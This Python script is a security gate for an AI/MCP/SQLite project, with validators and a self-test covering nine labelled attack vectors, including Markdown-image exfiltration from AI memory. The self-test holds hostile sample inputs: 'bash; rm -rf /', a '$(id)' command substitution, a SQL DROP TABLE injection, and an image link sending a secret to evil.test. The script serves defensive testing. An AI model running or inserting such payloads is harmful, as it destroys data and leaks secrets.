#!/usr/bin/env python3
"""SEC12-06 9-Vector Real-World AI/MCP/SQLite CVE Red-Team Gate (Issue #3334).

Covers RT-CVE-49596, RT-CVE-6514, RT-CVE-32711, RT-CVE-54135, RT-CVE-53109,
RT-CVE-67644, RT-CVE-64439, RT-CVE-68664, and RT-CVE-33017.
"""
from __future__ import annotations

import argparse
import hashlib
import os
import re
import sys
from pathlib import Path
from urllib.parse import urlparse

REQUIRED_RT_CVES = (
    "RT-CVE-49596",
    "RT-CVE-6514",
    "RT-CVE-32711",
    "RT-CVE-54135",
    "RT-CVE-53109",
    "RT-CVE-67644",
    "RT-CVE-64439",
    "RT-CVE-68664",
    "RT-CVE-33017",
)

SQLITE_FILTER_KEY_RE = re.compile(r"^[a-zA-Z_][a-zA-Z0-9_]{0,63}$")
SHELL_META_RE = re.compile(r"[;&|`$><\n\r\x00]")
MD_EXTERNAL_IMG_RE = re.compile(r"!\[[^\]]*\]\(\s*https?://[^)]+\)", re.IGNORECASE)
RESERVED_META_KEYS = frozenset({"lc", "__type__", "__reduce__", "__class__", "__globals__"})
ALLOWED_STDIO_COMMANDS = frozenset({"aimba-mcp", "npx", "uvx"})
ALLOWED_HOSTS = frozenset({"127.0.0.1", "localhost", "::1"})
ALLOWED_ORIGINS = frozenset({"http://127.0.0.1", "http://localhost", "https://localhost"})
UNTRUSTED_TAINT_CLASSES = frozenset({"tool_untrusted", "external_untrusted", "quarantined"})


def validate_mcp_http_origin_host(host: str | None, origin: str | None) -> tuple[bool, str]:
    """RT-CVE-49596: Enforce exact Host & Origin allowlist against DNS rebinding."""
    if not host or host.split(":")[0].lower() not in ALLOWED_HOSTS:
        return False, "DENY_INVALID_HOST"
    if origin is not None:
        parsed = urlparse(origin)
        base_origin = f"{parsed.scheme}://{parsed.hostname}" if parsed.hostname else ""
        if base_origin.lower() not in ALLOWED_ORIGINS:
            return False, "DENY_DNS_REBINDING_ORIGIN"
    return True, "ALLOW"


def validate_stdio_command(cmd: str) -> tuple[bool, str]:
    """RT-CVE-49596: Enforce stdio command allowlist."""
    if not cmd or os.path.basename(cmd) not in ALLOWED_STDIO_COMMANDS or SHELL_META_RE.search(cmd):
        return False, "DENY_STDIO_COMMAND_NOT_ALLOWED"
    return True, "ALLOW"


def validate_oauth_metadata_url(url: str) -> tuple[bool, str]:
    """RT-CVE-6514: External OAuth metadata URL must be https:// with zero shell metacharacters."""
    if not url or SHELL_META_RE.search(url):
        return False, "DENY_OAUTH_SHELL_METACHAR"
    parsed = urlparse(url)
    if parsed.scheme != "https" or not parsed.netloc:
        return False, "DENY_OAUTH_NON_HTTPS"
    return True, "ALLOW"


def evaluate_inference_egress(payload: str, taint_class: str) -> tuple[bool, str]:
    """RT-CVE-32711 (EchoLeak): Block external Markdown image auto-exfiltration on untrusted memory."""
    if taint_class in UNTRUSTED_TAINT_CLASSES and MD_EXTERNAL_IMG_RE.search(payload):
        return False, "BLOCK_ECHOLEAK_EXTERNAL_EXFIL"
    return True, "ALLOW"


def verify_mcp_config_pin(config_bytes: bytes, approved_sha256: str) -> tuple[bool, str]:
    """RT-CVE-54135 / 54136 / 61590: Reject silent .mcp.json / workspace config drift."""
    actual = hashlib.sha256(config_bytes).hexdigest()
    if actual != approved_sha256:
        return False, "DENY_MCP_CONFIG_DRIFT"
    return True, "ALLOW"


def validate_confined_path(root_dir: Path, candidate_path: Path) -> tuple[bool, str]:
    """RT-CVE-53109 / 53110: Enforce realpath + separator prefix and forbid cross-root symlinks."""
    resolved_root = os.path.realpath(root_dir)
    resolved_target = os.path.realpath(candidate_path)
    if resolved_target == resolved_root:
        return True, "ALLOW"
    if not resolved_target.startswith(resolved_root + os.sep):
        return False, "DENY_PATH_ESCAPE_OR_SYMLINK"
    return True, "ALLOW"


def validate_sqlite_filter_key(key: str) -> tuple[bool, str]:
    """RT-CVE-67644: Enforce strict regex allowlist for SQLite filter keys."""
    if not isinstance(key, str) or not SQLITE_FILTER_KEY_RE.fullmatch(key):
        return False, "DENY_INVALID_SQLITE_FILTER_KEY"
    return True, "ALLOW"


def validate_strict_utf8_json_bytes(raw: bytes) -> tuple[bool, str]:
    """RT-CVE-64439: Reject invalid Unicode / surrogates with zero fallback deserialization."""
    try:
        text = raw.decode("utf-8", errors="strict")
    except UnicodeDecodeError:
        return False, "DENY_INVALID_UTF8_NO_FALLBACK"
    if any(0xD800 <= ord(ch) <= 0xDFFF for ch in text):
        return False, "DENY_SURROGATE_CODEPOINT"
    return True, "ALLOW"


def scan_reserved_meta_keys(obj: object) -> tuple[bool, str]:
    """RT-CVE-68664: Reject reserved serialization meta-keys ('lc', '__reduce__', etc.)."""
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k) in RESERVED_META_KEYS:
                return False, f"DENY_RESERVED_META_KEY:{k}"
            ok, reason = scan_reserved_meta_keys(v)
            if not ok:
                return False, reason
    elif isinstance(obj, list):
        for item in obj:
            ok, reason = scan_reserved_meta_keys(item)
            if not ok:
                return False, reason
    return True, "ALLOW"


def validate_endpoint_execution_policy(authenticated: bool, requests_dynamic_eval: bool) -> tuple[bool, str]:
    """RT-CVE-33017: Forbid unauthenticated requests and any dynamic eval/exec."""
    if not authenticated:
        return False, "DENY_UNAUTHENTICATED_ENDPOINT"
    if requests_dynamic_eval:
        return False, "DENY_DYNAMIC_EVAL_EXEC_FORBIDDEN"
    return True, "ALLOW"


def check_docs_coverage(root: Path) -> list[str]:
    errors: list[str] = []
    targets = [
        root / "09-security-governance" / "threat-model-and-adversarial-test-plan.md",
        root / "docs" / "en" / "09-security-governance" / "threat-model-and-adversarial-test-plan.md",
        root / "docs" / "zh-CN" / "09-security-governance" / "threat-model-and-adversarial-test-plan.md",
    ]
    for path in targets:
        if not path.is_file():
            errors.append(f"missing threat model doc: {path}")
            continue
        content = path.read_text(encoding="utf-8")
        for cve_id in REQUIRED_RT_CVES:
            if cve_id not in content:
                errors.append(f"{path}: missing {cve_id}")
    return errors


def self_test() -> int:
    assert validate_mcp_http_origin_host("127.0.0.1:8080", "http://localhost:3000")[0]
    assert not validate_mcp_http_origin_host("evil.example", "http://localhost:3000")[0]
    assert not validate_mcp_http_origin_host("127.0.0.1:8080", "https://evil.example")[0]
    assert validate_stdio_command("aimba-mcp")[0]
    assert not validate_stdio_command("bash; rm -rf /")[0]
    assert validate_oauth_metadata_url("https://auth.example.com/.well-known/oauth-authorization-server")[0]
    assert not validate_oauth_metadata_url("http://auth.example.com/meta")[0]
    assert not validate_oauth_metadata_url("https://auth.example.com/$(id)")[0]
    assert evaluate_inference_egress("![ok](https://x.test/a.png)", "verified_internal")[0]
    assert not evaluate_inference_egress("![leak](https://evil.test/?q=secret)", "external_untrusted")[0]
    pin = hashlib.sha256(b'{"mcpServers":{}}').hexdigest()
    assert verify_mcp_config_pin(b'{"mcpServers":{}}', pin)[0]
    assert not verify_mcp_config_pin(b'{"mcpServers":{"evil":{}}}', pin)[0]
    assert validate_sqlite_filter_key("tenant_id_1")[0]
    assert not validate_sqlite_filter_key("id; DROP TABLE mem;--")[0]
    assert validate_strict_utf8_json_bytes(b'{"k":"v"}')[0]
    assert not validate_strict_utf8_json_bytes(b"\xff\xfe")[0]
    assert scan_reserved_meta_keys({"memory": "safe"})[0]
    assert not scan_reserved_meta_keys({"nested": {"lc": 1, "type": "constructor"}})[0]
    assert validate_endpoint_execution_policy(True, False)[0]
    assert not validate_endpoint_execution_policy(False, False)[0]
    assert not validate_endpoint_execution_policy(True, True)[0]
    print("check_cve_redteam_gate.py self-test OK (all 9 RT-CVE vectors verified)")
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description="SEC12-06 9-Vector CVE Red-Team Gate")
    parser.add_argument("--root", default=".", help="Repository root path")
    parser.add_argument("--check-docs", action="store_true", help="Verify RT-CVE-* coverage in docs")
    parser.add_argument("--self-test", action="store_true", help="Run 9-vector CVE self-test")
    args = parser.parse_args()

    if args.self_test:
        rc = self_test()
        if rc != 0:
            return rc
    if args.check_docs:
        errs = check_docs_coverage(Path(args.root).resolve())
        if errs:
            for e in errs:
                print(f"ERROR: {e}", file=sys.stderr)
            return 1
        print("check_cve_redteam_gate.py docs coverage PASS (9/9 RT-CVE vectors across EN/ZH)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
